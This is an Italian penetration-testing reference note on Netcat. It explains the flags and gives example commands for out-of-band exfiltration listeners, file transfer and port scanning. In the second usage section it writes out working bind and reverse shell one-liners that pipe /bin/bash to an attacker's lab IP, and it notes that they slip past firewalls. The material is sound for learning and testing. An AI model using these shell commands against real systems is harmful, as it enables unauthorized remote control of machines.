---
tags: [tool, cybersec, network-scanning, exploitation]
aliases: [Netcat]
ports_protocols: [TCP, UDP, HTTP/80]
privileges: "user | root/sudo (per porte < 1024 come la 80)"
opsec_noise: "Medio (connessioni TCP/UDP dirette in chiaro)"
date: 2026-12-13
---

# 🛠️ nc

## 📖 Descrizione e Funzionamento

**Netcat (`nc`)** è un'utility di rete versatile per leggere e scrivere dati su connessioni TCP/UDP. Nel penetration testing viene utilizzata principalmente per attivare **listener** in ascolto (es. per ricevere dati esfiltrati tramite **Out-of-Band SQLi** o gestire **Reverse Shell** e **Bind Shell**).

## 💻 Sintassi Base / Avvio

```bash
nc -lvp <porta>
```

## 🚩 Opzioni, Flag e Moduli Principali

- `-l` → **Listen:** Mette Netcat in ascolto per connessioni in ingresso.
- `-v` → **Verbose:** Mostra dettagli sulle connessioni stabilite.
- `-p <porta>` → **Port:** Specifica la porta locale su cui ascoltare (es. `80`).
- `-e <programma>` → **Execute:** Collega `stdin`/`stdout`/`stderr` del socket a un interprete di comandi (`/bin/bash` su Linux, `cmd.exe` su Windows) per Bind o Reverse Shell.
- `-n` → **Numeric:** Disabilita la risoluzione DNS.
- `-z` → **Zero-I/O:** Modalità di scansione rapida delle porte.

## 🚀 Utilizzi Pratici e Analisi Output

### 1. Attivazione di un listener per OAST o Reverse Shell

- **Obiettivo:** Ricevere connessioni HTTP fuori banda (es. da `UTL_HTTP.request` in Oracle) o una shell inversa dal target.
- **Comando:**
  ```bash
  sudo nc -lvp 80
  ```
- **Output di esempio e lettura:**
  ```text
  Listening on 0.0.0.0 80
  ```
  > **Analisi:** Le connessioni in ingresso dal server target mostrano l'IP sorgente e l'eventuale payload (es. URL con dati esfiltrati).

### 2. Bind Shell, Reverse Shell, Trasferimento File e Port Scan

- **Obiettivo:** Ottenere una shell remota (diretta o inversa), trasferire file o eseguire una scansione porte rapida.
- **Comando:**
  ```bash
  # Bind Shell (su vittima) -> connessione (da attaccante):
  nc -lvp 1234 -e /bin/bash
  nc -nv 192.168.78.6 1234
  # Reverse Shell (listener attaccante) -> connessione (da vittima):
  nc -lvp 666
  nc 192.168.78.147 666 -e /bin/bash
  # Trasferimento file e Zero-I/O port scan:
  nc -lvp 1234 > output.txt
  nc -nv <IP> 1234 < input.txt
  nc -z <IP> <intervallo_porte>
  ```
- **Output di esempio e lettura:**
  ```text
  listening on [any] 666 ...
  connect to [192.168.78.147] from (UNKNOWN) [192.168.78.6] 32994
  ```
  > **Analisi:** La Reverse Shell elude i firewall perimetrali perché la connessione origina dall'interno verso l'esterno.

## ⚠️ Note Operative, Limiti e Falsi Positivi

- **Privilegi e Requisiti:** Richiede `sudo` per mettersi in ascolto su porte privilegiate (< 1024).
- **Limiti e Falsi Positivi:** Le connessioni standard di Netcat non sono cifrate.

## 🛡️ Rilevamento e Difesa (Blue Team)

- Applicare egress filtering sui firewall per bloccare connessioni in uscita non autorizzate da server web o database (mitiga Reverse Shell e OAST).

## 🔗 Argomenti Correlati

- **Teoria:** [[sql-injection]] · [[post-sfruttamento-persistenza-e-pivoting]] · [[infrastrutture-c2-e-living-off-the-land]]
- **Tool correlati:** [[sqlmap]] · [[msfconsole]]
- **Playbook:** N/D
